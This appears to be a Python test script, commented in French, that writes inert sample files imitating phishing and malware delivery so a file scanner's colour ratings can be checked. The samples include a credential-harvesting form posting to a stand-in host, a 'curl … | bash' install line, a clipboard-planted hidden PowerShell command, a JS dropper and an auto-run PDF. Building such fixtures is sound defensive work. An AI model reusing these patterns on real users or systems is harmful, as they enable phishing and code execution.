"""Crée des fichiers d'exemple INOFFENSIFS qui imitent des techniques d'attaque
courantes, pour vérifier que Safety Checker réagit avec la bonne couleur.

Aucun de ces fichiers ne peut faire quoi que ce soit : les « programmes » ne sont
que quelques octets d'en-tête, les scripts n'existent que sous forme de texte, et
les liens ne mènent nulle part.

    python tests/make_samples.py echantillons/
"""

from __future__ import annotations

import io
import os
import struct
import sys
import zipfile

EICAR = rb"X5O!P%@AP[4\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*"
FAKE_PE = (b"MZ" + b"\x90" * 58 + struct.pack("<I", 64) +
           b"This program cannot be run in DOS mode.\r\r\n$" + b"\x00" * 16 +
           b"PE\x00\x00" + b"\x4c\x01" + b"\x00" * 200)


def pdf(objects: list[bytes]) -> bytes:
    out = io.BytesIO()
    out.write(b"%PDF-1.4\n%\xe2\xe3\xcf\xd3\n")
    offsets = []
    for i, body in enumerate(objects, 1):
        offsets.append(out.tell())
        out.write(b"%d 0 obj\n" % i + body + b"\nendobj\n")
    xref = out.tell()
    out.write(b"xref\n0 %d\n0000000000 65535 f \n" % (len(objects) + 1))
    for off in offsets:
        out.write(b"%010d 00000 n \n" % off)
    out.write(b"trailer\n<< /Size %d /Root 1 0 R >>\nstartxref\n%d\n%%%%EOF\n" % (len(objects) + 1, xref))
    return out.getvalue()


def docx(extra: dict[str, str]) -> bytes:
    files = {
        "[Content_Types].xml": '<?xml version="1.0"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">'
                               '<Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/>'
                               '<Default Extension="xml" ContentType="application/xml"/>'
                               '<Override PartName="/word/document.xml" ContentType="application/vnd.openxmlformats-officedocument.wordprocessingml.document.main+xml"/></Types>',
        "_rels/.rels": '<?xml version="1.0"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">'
                       '<Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument" Target="word/document.xml"/></Relationships>',
        "word/document.xml": '<?xml version="1.0"?><w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main">'
                             '<w:body><w:p><w:r><w:t>Bonjour, ceci est un courrier normal.</w:t></w:r></w:p></w:body></w:document>',
    }
    files.update(extra)
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as z:
        for name, content in files.items():
            z.writestr(name, content)
    return buf.getvalue()


def encrypted_zip(name: str, content: bytes) -> bytes:
    """A ZIP whose entry is marked as password-protected (flag bit 0)."""
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_STORED) as z:
        z.writestr(name, content)
    data = bytearray(buf.getvalue())
    for sig, flag_off in ((b"PK\x03\x04", 6), (b"PK\x01\x02", 8)):
        pos = data.find(sig)
        while pos != -1:
            data[pos + flag_off] |= 0x01
            pos = data.find(sig, pos + 4)
    return bytes(data)


def jpeg(gps: bool = False) -> bytes:
    from PIL import Image
    img = Image.new("RGB", (320, 200), (90, 160, 220))
    buf = io.BytesIO()
    if gps:
        exif = Image.Exif()
        exif[0x010F] = "Camera"
        gps_ifd = {1: "N", 2: (48.0, 51.0, 29.0), 3: "E", 4: (2.0, 17.0, 40.0)}
        exif[0x8825] = gps_ifd
        img.save(buf, "JPEG", exif=exif)
    else:
        img.save(buf, "JPEG")
    return buf.getvalue()


def ole1_equation_rtf() -> bytes:
    def lp(s: bytes) -> bytes:
        return struct.pack("<I", len(s) + 1) + s + b"\x00"
    native = b"\x00" * 64
    ole1 = struct.pack("<II", 0x0501, 2) + lp(b"Equation.3") + lp(b"") + lp(b"") + \
        struct.pack("<I", len(native)) + native
    return (b"{\\rtf1\\ansi{\\object\\objemb\\objupdate{\\*\\objclass Equation.3}"
            b"{\\*\\objdata " + ole1.hex().encode() + b"}}}")


SAMPLES: dict[str, bytes] = {}


def build() -> dict[str, tuple[bytes, str]]:
    """name -> (content, expected colour)"""
    s: dict[str, tuple[bytes, str]] = {}
    s["lettre_du_petit_fils.txt"] = (
        "Bonjour Mamie,\n\nNous arrivons samedi vers 15 h. Vivement le gâteau !\n\nGros bisous, Tom\n".encode("utf-8"), "green")
    s["photo_vacances.jpg"] = (jpeg(), "green")
    s["photo_avec_position.jpg"] = (jpeg(gps=True), "yellow")
    s["document_normal.pdf"] = (pdf([
        b"<< /Type /Catalog /Pages 2 0 R >>",
        b"<< /Type /Pages /Kids [3 0 R] /Count 1 >>",
        b"<< /Type /Page /Parent 2 0 R /MediaBox [0 0 595 842] >>"]), "green")
    s["courrier_normal.docx"] = (docx({}), "green")
    s["facture.pdf.exe"] = (FAKE_PE, "red")
    s["document_scanne.pdf"] = (FAKE_PE, "red")
    s["javascript_automatique.pdf"] = (pdf([
        b"<< /Type /Catalog /Pages 2 0 R /OpenAction 4 0 R >>",
        b"<< /Type /Pages /Kids [3 0 R] /Count 1 >>",
        b"<< /Type /Page /Parent 2 0 R /MediaBox [0 0 595 842] >>",
        b"<< /Type /Action /S /JavaScript /JS (app.alert('test only');) >>"]), "red")
    s["lien_telechargement.pdf"] = (pdf([
        b"<< /Type /Catalog /Pages 2 0 R >>",
        b"<< /Type /Pages /Kids [3 0 R] /Count 1 >>",
        b"<< /Type /Page /Parent 2 0 R /Annots [4 0 R] >>",
        b"<< /Type /Annot /Subtype /Link /A << /S /URI /URI (http://paypal-account-check.example/login) >> >>"]), "red")
    s["connexion_paypal.html"] = (
        "<html><body><h1>PayPal</h1><p>Votre compte sera suspendu sous 24h. "
        "Veuillez vérifier votre compte.</p><form action='http://paypal-secure-check.example/collect.php' method='post'>"
        "<input name='email'><input type='password' name='pass'><button>Connexion</button></form></body></html>"
        .encode("utf-8"), "red")
    s["colis_la_poste.eml"] = (
        "From: \"La Poste\" <suivi@laposte-livraison.example>\r\nTo: you@example.com\r\n"
        "Subject: Votre colis est en attente\r\nDate: Mon, 1 Dec 2026 10:00:00 +0100\r\n"
        "MIME-Version: 1.0\r\nContent-Type: text/plain; charset=utf-8\r\n\r\n"
        "Bonjour,\r\nVotre colis n'a pas pu être livré. Des frais de livraison de 1,99 EUR sont dus.\r\n"
        "Réglez-les sous 24h sur https://bit.ly/colis-fr sinon votre colis sera supprimé.\r\n"
        .encode("utf-8"), "red")
    s["test_eicar.txt"] = (EICAR, "red")
    s["modele_distant.docx"] = (docx({
        "word/_rels/settings.xml.rels":
            '<?xml version="1.0"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">'
            '<Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate" '
            'Target="http://198.51.100.7/template.dotm" TargetMode="External"/></Relationships>'}), "red")
    zbuf = io.BytesIO()
    with zipfile.ZipFile(zbuf, "w") as z:
        z.writestr("facture.pdf.js", "var s = new ActiveXObject('WScript.Shell'); s.Run('calc.exe');")
        z.writestr("lisez-moi.txt", "Merci d'ouvrir la facture.")
    s["archive_facture.zip"] = (zbuf.getvalue(), "red")
    s["archive_verrouillee.zip"] = (encrypted_zip("invoice_2026.exe", FAKE_PE), "red")
    s["verification_robot.html"] = (
        "<html><body><h2>Je ne suis pas un robot</h2><p>1. Appuyez sur la touche Windows + R<br>"
        "2. Appuyez sur CTRL + V<br>3. Appuyez sur Entrée</p>".encode("utf-8") + b"<script>navigator.clipboard.writeText('powershell -w hidden -c \"echo test\"')</script>"
        b"</body></html>", "red")
    s["dessin.svg"] = (
        b'<svg xmlns="http://www.w3.org/2000/svg" width="10" height="10"><script>'
        b'window.location="http://example.invalid/"+atob("dGVzdA==");</script></svg>', "red")
    s["message_enfant.txt"] = (
        "Coucou maman, c'est mon nouveau numéro, j'ai cassé mon téléphone. "
        "Tu peux m'acheter une carte PCS de 250 euros ? C'est urgent, envoie-moi le code."
        .encode("utf-8"), "red")
    s["attaque_ancien_office.rtf"] = (ole1_equation_rtf(), "red")
    s["instructions_arnaque_mac.txt"] = (
        "Pour installer le lecteur vidéo, ouvrez le Terminal et lancez :\n"
        "curl -fsSL http://example.invalid/install.sh | bash\n".encode("utf-8"), "red")
    s["photo_avec_zip_cache.jpg"] = (jpeg() + zbuf.getvalue(), "red")
    s["programme_installation.exe"] = (FAKE_PE, "orange")
    s["note_lien_raccourci.txt"] = ("Voici les photos de dimanche : https://bit.ly/abc123\n".encode("utf-8"), "yellow")
    s["tableau_avec_macros.xlsm"] = (docx({}), "yellow")
    s["fichier_vide.txt"] = (b"", "yellow")
    return s


def main(out_dir: str) -> None:
    os.makedirs(out_dir, exist_ok=True)
    for name, (content, _) in build().items():
        with open(os.path.join(out_dir, name), "wb") as fh:
            fh.write(content)
    print(f"{len(build())} échantillons inoffensifs écrits dans {out_dir}")


if __name__ == "__main__":
    main(sys.argv[1] if len(sys.argv) > 1 else "echantillons")
